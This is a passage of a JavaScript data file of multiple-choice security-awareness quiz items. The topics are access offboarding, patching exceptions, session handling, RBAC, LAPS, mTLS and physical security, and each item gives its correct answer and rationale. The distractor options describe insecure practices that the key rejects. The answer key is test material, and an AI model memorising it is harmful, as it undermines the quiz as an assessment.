        "Leave deactivated HR employees active in downstream SaaS apps",
        "Disable SSO and use local passwords for every SaaS tool"
      ],
      answer: "Enable SCIM so user onboarding, role changes, and offboarding automatically sync from your central IdP",
      why: "SCIM automation closes the offboarding gap where terminated users retain access to downstream SaaS apps."
    },
    {
      prompt: "An engineer asks to exempt a legacy Windows Server 2012 box from security patching because they are worried a reboot might break an old app.",
      options: [
        "Require formal risk acceptance, network micro-segmentation, compensating WAF/IPS controls, and a migration timeline",
        "Grant a permanent verbal patch exemption with no extra controls",
        "Expose the unpatched server directly to the internet",
        "Disable endpoint monitoring on the legacy server"
      ],
      answer: "Require formal risk acceptance, network micro-segmentation, compensating WAF/IPS controls, and a migration timeline",
      why: "Unpatchable legacy systems require documented risk sign-off, strict isolation, and compensating controls."
    },
    {
      prompt: "A developer builds a customer-facing password reset feature. Which flow is most secure?",
      options: [
        "Generate a single-use, cryptographically random time-limited token sent to the verified email without revealing account existence",
        "Email the user's existing password back to them in plain text",
        "Use a predictable sequential reset ID like `/reset?id=10045`",
        "Reset the password to `Welcome2026!` automatically"
      ],
      answer: "Generate a single-use, cryptographically random time-limited token sent to the verified email without revealing account existence",
      why: "Single-use high-entropy tokens prevent token guessing and account enumeration."
    },
    {
      prompt: "A new third-party SaaS vendor will process sensitive employee health and benefits data (ePHI).",
      options: [
        "Complete a Vendor Risk Assessment, verify SOC 2 Type II / HIPAA controls, and sign a Business Associate Agreement (BAA) before sharing data",
        "Upload the employee spreadsheet immediately to speed up onboarding",
        "Skip security review if the vendor offers a free trial",
        "Send employee SSNs over unencrypted email"
      ],
      answer: "Complete a Vendor Risk Assessment, verify SOC 2 Type II / HIPAA controls, and sign a Business Associate Agreement (BAA) before sharing data",
      why: "Third-party risk management and legal agreements (BAA/DPA) are required before transmitting regulated data."
    },
    {
      prompt: "An administrator configures session timeout settings for an internal financial web portal.",
      options: [
        "Enforce short idle session timeouts (15 to 30 minutes) and absolute maximum session lifetimes requiring re-authentication",
        "Keep user sessions logged in forever until they manually click Logout",
        "Store permanent session tokens in `localStorage` without expiration",
        "Disable session invalidation when a user changes their password"
      ],
      answer: "Enforce short idle session timeouts (15 to 30 minutes) and absolute maximum session lifetimes requiring re-authentication",
      why: "Bounded session lifetimes limit the window of opportunity if a session token is hijacked or a terminal is left unattended."
    },
    {
      prompt: "A user asks why they cannot reuse their last 10 corporate passwords when setting a new password.",
      options: [
        "Password history enforcement prevents cycling back to previously exposed or predictable passwords",
        "Active Directory crashes if a password hash repeats",
        "Old passwords use more network bandwidth",
        "Reuse is actually recommended by security frameworks"
      ],
      answer: "Password history enforcement prevents cycling back to previously exposed or predictable passwords",
      why: "Enforcing password history stops users from alternating between two favorite passwords."
    },
    {
      prompt: "Your security team sets up role-based access in a multi-tenant SaaS application. What must be verified on every backend API request?",
      options: [
        "Server-side authorization verifying both the user's role AND that the requested record belongs to their tenant",
        "Only check if the user has a valid login cookie",
        "Rely on hiding unauthorized buttons in the frontend React UI",
        "Trust the `tenant_id` sent in an unverified client header"
      ],
      answer: "Server-side authorization verifying both the user's role AND that the requested record belongs to their tenant",
      why: "Enforcing tenant isolation and RBAC server-side prevents cross-tenant data leaks and privilege escalation."
    },
    {
      prompt: "An employee is moving from full-time staff to a part-time external advisory role.",
      options: [
        "Deprovision their full-time employee account and create a separate scoped contractor/advisor account with fresh approvals",
        "Keep their full-time internal account active indefinitely",
        "Let them keep corporate laptop admin rights as a courtesy",
        "Grant broad access to all internal Slack channels"
      ],
      answer: "Deprovision their full-time employee account and create a separate scoped contractor/advisor account with fresh approvals",
      why: "Employment classification changes require clean account lifecycle transitions to prevent lingering insider access."
    },
    {
      prompt: "A security policy prohibits using production customer databases in lower development/testing environments.",
      options: [
        "Use synthetic or properly anonymized/masked datasets in dev and staging environments",
        "Copy the live production database directly to developers' laptops for realistic testing",
        "Allow unmasked production PII in staging if developers sign a sticky note",
        "Host the staging database without authentication"
      ],
      answer: "Use synthetic or properly anonymized/masked datasets in dev and staging environments",
      why: "Dev/staging environments have weaker access controls and wider access; using production PII there creates major breach exposure."
    },
    {
      prompt: "A DevOps engineer configures Kubernetes RBAC for a monitoring agent that only needs to read pod metrics.",
      options: [
        "Bind a narrow `ClusterRole` allowing only `get` and `list` on `pods` and `nodes`",
        "Bind the built-in `cluster-admin` role to the monitoring service account",
        "Grant `create` and `delete` permissions across all namespaces",
        "Disable RBAC authorization on the API server"
      ],
      answer: "Bind a narrow `ClusterRole` allowing only `get` and `list` on `pods` and `nodes`",
      why: "Scoping Kubernetes RBAC to read-only metrics prevents a compromised monitoring pod from taking over the cluster."
    },
    {
      prompt: "An employee receives an email asking them to verify their corporate identity by sending a photo of their employee badge and driver's license.",
      options: [
        "Deny and report to Security; never send identity documents over unverified email requests",
        "Reply with photos of both IDs immediately",
        "Post the badge photo in a public channel to verify",
        "Send only the driver's license photo"
      ],
      answer: "Deny and report to Security; never send identity documents over unverified email requests",
      why: "Attackers use stolen badge/ID photos to impersonate employees during helpdesk social engineering calls."
    },
    {
      prompt: "Your organization implements Zero Trust Network Access (ZTNA) instead of traditional flat perimeter VPN access.",
      options: [
        "Verify user identity, MFA, and device health continuously per application rather than trusting anyone inside the LAN",
        "Trust every device automatically once it plugs into an office Ethernet port",
        "Remove authentication from internal web apps",
        "Allow unmanaged devices onto the internal corporate subnet"
      ],
      answer: "Verify user identity, MFA, and device health continuously per application rather than trusting anyone inside the LAN",
      why: "Zero Trust eliminates implicit trust based on network location and enforces continuous per-session verification."
    },
    {
      prompt: "A system administrator creates a local backup admin account on 200 Windows servers using the exact same password.",
      options: [
        "Deploy Windows LAPS (Local Administrator Password Solution) so every server has a unique, automatically rotated local admin password",
        "Keep the same password across all 200 servers so it is easy to memorize",
        "Store the shared password in a plaintext batch script on SYSVOL",
        "Disable local administrator auditing"
      ],
      answer: "Deploy Windows LAPS (Local Administrator Password Solution) so every server has a unique, automatically rotated local admin password",
      why: "Shared local admin passwords let an attacker who compromises one machine pivot laterally across all 200 servers."
    },
    {
      prompt: "A cloud architect configures IAM policies using Attribute-Based Access Control (ABAC) tags such as `Project=Alpha` and `Env=Staging`.",
      options: [
        "Allow engineers to manage only resources whose tags match their assigned project and environment attributes",
        "Let any user modify resource tags freely without restriction",
        "Remove tag conditions from production IAM policies",
        "Grant wildcard `*` permissions when tags are missing"
      ],
      answer: "Allow engineers to manage only resources whose tags match their assigned project and environment attributes",
      why: "ABAC scales least privilege dynamically using verified identity and resource tags (provided tag modification is locked down)."
    },
    {
      prompt: "An employee reports that their corporate smartphone was stolen while traveling.",
      options: [
        "Immediately revoke active SSO/OAuth tokens, suspend the mobile device in MDM, and issue a remote wipe",
        "Wait 2 weeks to see if the phone is returned",
        "Only change their desktop wallpaper",
        "Leave email sync active so you can track who reads their messages"
      ],
      answer: "Immediately revoke active SSO/OAuth tokens, suspend the mobile device in MDM, and issue a remote wipe",
      why: "Revoking tokens and wiping the MDM container protects corporate email, Slack, and authenticator sessions."
    },
    {
      prompt: "A database security policy requires masking credit card numbers in customer support screens so agents only see the last 4 digits (`****-****-****-4821`).",
      options: [
        "Enforce server-side data masking/tokenization in the API response so full PANs are never sent to the browser",
        "Send the full 16-digit card number to the browser and hide it with CSS stars",
        "Log full credit card numbers in application debug files",
        "Allow support agents to toggle full card visibility without logging"
      ],
      answer: "Enforce server-side data masking/tokenization in the API response so full PANs are never sent to the browser",
      why: "Masking in the frontend UI still exposes full card numbers in browser DevTools network responses; masking must happen server-side."
    },
    {
      prompt: "A team asks to disable Multi-Factor Authentication on a service account because automated scripts cannot tap a phone push prompt.",
      options: [
        "Replace the interactive user account with a non-interactive workload identity / certificate / managed identity with scoped permissions",
        "Use a human user account with MFA turned off",
        "Hardcode a static password that never expires",
        "Allow interactive console logins from any IP for that service account"
      ],
      answer: "Replace the interactive user account with a non-interactive workload identity / certificate / managed identity with scoped permissions",
      why: "Non-human workloads should use managed identities or short-lived certificates and be blocked from interactive human sign-ins."
    },
    {
      prompt: "A security audit discovers 12 former employees still have active accounts in a third-party marketing SaaS tool not connected to SSO.",
      options: [
        "Deprovision all 12 accounts immediately, enforce SAML/OIDC SSO + SCIM, and add the tool to offboarding checklists",
        "Leave them active until the annual license renewal",
        "Reset their passwords to a shared team password",
        "Ignore shadow SaaS accounts during offboarding"
      ],
      answer: "Deprovision all 12 accounts immediately, enforce SAML/OIDC SSO + SCIM, and add the tool to offboarding checklists",
      why: "Unfederated SaaS tools are a frequent blind spot during offboarding; centralizing via SSO/SCIM prevents orphaned access."
    },
    {
      prompt: "An engineer wants to push emergency hotfix code directly to production servers over SSH without going through Git or CI/CD.",
      options: [
        "Deny manual SSH code edits and use an expedited, peer-reviewed emergency CI/CD pipeline so changes remain auditable",
        "Allow manual live edits on production servers whenever things are busy",
        "Disable Git commit signing permanently",
        "Turn off configuration drift detection"
      ],
      answer: "Deny manual SSH code edits and use an expedited, peer-reviewed emergency CI/CD pipeline so changes remain auditable",
      why: "Even emergency hotfixes must flow through version control and peer review to prevent unreviewed regressions or backdoors."
    },
    {
      prompt: "A user asks why their account was automatically locked after 5 failed login attempts within 2 minutes.",
      options: [
        "Account lockout thresholds slow down automated online password guessing and brute-force attacks",
        "The server ran out of memory storing login timestamps",
        "Lockouts only happen when Caps Lock is turned on",
        "Account lockouts should be disabled on all public portals"
      ],
      answer: "Account lockout thresholds slow down automated online password guessing and brute-force attacks",
      why: "Rate-limiting and progressive lockouts protect accounts against rapid online password brute-forcing."
    },
    {
      prompt: "A compliance framework requires quarterly access reviews for all privileged roles (Domain Admins, Cloud Admins, Database Admins).",
      options: [
        "Require documented manager/system-owner sign-off removing any user who no longer requires privileged access",
        "Auto-approve all privileged users every quarter without review",
        "Let admins certify their own access without manager oversight",
        "Skip privileged reviews if no breaches occurred that quarter"
      ],
      answer: "Require documented manager/system-owner sign-off removing any user who no longer requires privileged access",
      why: "Independent periodic review of high-privilege groups is a foundational governance control in SOC 2, ISO 27001, and PCI-DSS."
    },
    {
      prompt: "A developer builds an internal API that returns user profile data and asks whether authentication alone is enough.",
      options: [
        "No, pair authentication (who you are) with fine-grained authorization (what you are allowed to access) on every request",
        "Yes, any logged-in user should be able to query any other user's ID",
        "Authorization is only needed for admin dashboards",
        "Checking authorization once at login is sufficient for all future API calls"
      ],
      answer: "No, pair authentication (who you are) with fine-grained authorization (what you are allowed to access) on every request",
      why: "Authentication verifies identity, while per-request authorization prevents IDOR/BOLA horizontal and vertical privilege escalation."
    },
    {
      prompt: "A company adopts a 'Clean Desk and Clear Screen' security policy across all office locations.",
      options: [
        "Lock screens whenever stepping away and secure printed confidential documents in locked cabinets",
        "Leave printed payroll reports on desks overnight for convenience",
        "Tape Wi-Fi passwords onto conference room whiteboards",
        "Keep visitor badges uncollected at the front entrance"
      ],
      answer: "Lock screens whenever stepping away and secure printed confidential documents in locked cabinets",
      why: "Physical security controls prevent shoulder surfing, tailgating theft, and exposure of printed sensitive records."
    },
    {
      prompt: "An employee receives a browser prompt asking to save their corporate SSO password inside an unmanaged personal Google Chrome profile.",
      options: [
        "Block password saving in personal browser profiles via MDM/GPO and use the approved enterprise password manager",
        "Save all corporate passwords in personal Chrome profiles synced to personal Gmail",
        "Store SSO passwords in an unencrypted text file on the Desktop",
        "Share browser profiles with family members on home computers"
      ],
      answer: "Block password saving in personal browser profiles via MDM/GPO and use the approved enterprise password manager",
      why: "Personal browser sync exposes corporate passwords to home devices and commodity info-stealer malware."
    },
    {
      prompt: "A security architect reviews a new microservice architecture and sees internal services communicating over plain HTTP inside the cluster.",
      options: [
        "Enforce mutual TLS (mTLS) so services cryptographically authenticate each other and encrypt east-west traffic",
        "Leave all internal traffic unencrypted because firewalls stop external attackers",
        "Use hardcoded shared API keys in URL query strings",
        "Disable service identity certificates"
      ],
      answer: "Enforce mutual TLS (mTLS) so services cryptographically authenticate each other and encrypt east-west traffic",
      why: "Zero Trust applies inside the network too: mTLS prevents lateral sniffing and spoofing between microservices."
    },
    {
      prompt: "A user asks to install a cracked/pirated copy of paid video editing software on their corporate laptop to save budget.",
      options: [
        "Deny strictly; pirated software is a top vector for trojans/info-stealers and violates licensing compliance",
        "Allow if the user runs a quick antivirus scan on the torrent file",
        "Approve for creative teams only",
        "Disable EDR temporarily while installing the crack"
      ],
      answer: "Deny strictly; pirated software is a top vector for trojans/info-stealers and violates licensing compliance",
      why: "Cracked software routinely bundles backdoors and info-stealers while creating legal copyright liability."
    },
    {
      prompt: "Your security team configures Conditional Access rules for corporate cloud applications.",
      options: [
        "Block sign-ins from anonymized proxy/Tor networks, require MFA, and enforce compliant device posture",
        "Allow logins from any country and any unmanaged device without MFA",
        "Exempt executive accounts from Conditional Access rules",
        "Disable risk-based sign-in policies"
      ],
      answer: "Block sign-ins from anonymized proxy/Tor networks, require MFA, and enforce compliant device posture",
      why: "Risk-based Conditional Access stops credential stuffing and token replay from anomalous networks."
    },
    {
      prompt: "An employee notices a stranger tailgating behind them through a badge-controlled data center door without scanning a badge.",
      options: [
        "Politely challenge the individual, ask them to badge in separately, and notify Physical Security immediately",
        "Hold the door open to be polite",
        "Ignore it as long as the person is wearing business attire",
        "Lend them your own employee badge for the afternoon"
      ],
      answer: "Politely challenge the individual, ask them to badge in separately, and notify Physical Security immediately",
      why: "Enforcing one-badge-per-entry prevents physical tailgating breaches into restricted facilities."
    },
    {
      prompt: "A security policy defines 'Data Retention and Disposal' rules for retired corporate hard drives and SSDs.",
      options: [
        "Perform cryptographic erasure / NIST SP 800-88 compliant sanitization or physical shredding with a Certificate of Destruction",
        "Throw old hard drives into the regular office recycling bin",
        "Run a quick format and resell the drives online",
        "Leave retired drives in an unlocked storage closet"
      ],
      answer: "Perform cryptographic erasure / NIST SP 800-88 compliant sanitization or physical shredding with a Certificate of Destruction",
      why: "Quick formatting leaves recoverable data; certified sanitization or destruction prevents data recovery from retired media."
    },
    {
      prompt: "A senior engineer proposes giving every employee read-only access to the security incident response Slack channel during live breaches.",
      options: [
        "Restrict live incident war-room channels to authorized IR responders, Legal, and leadership on a need-to-know basis",
        "Broadcast live breach indicators and compromised usernames company-wide",
        "Post active attacker IOCs on the public company status page during triage",
        "Invite external vendors into the confidential IR channel automatically"
      ],
      answer: "Restrict live incident war-room channels to authorized IR responders, Legal, and leadership on a need-to-know basis",
      why: "Confidential incident communications prevent tipping off a potentially compromised insider or leaking sensitive legal/forensic details."
    }
  ]
};
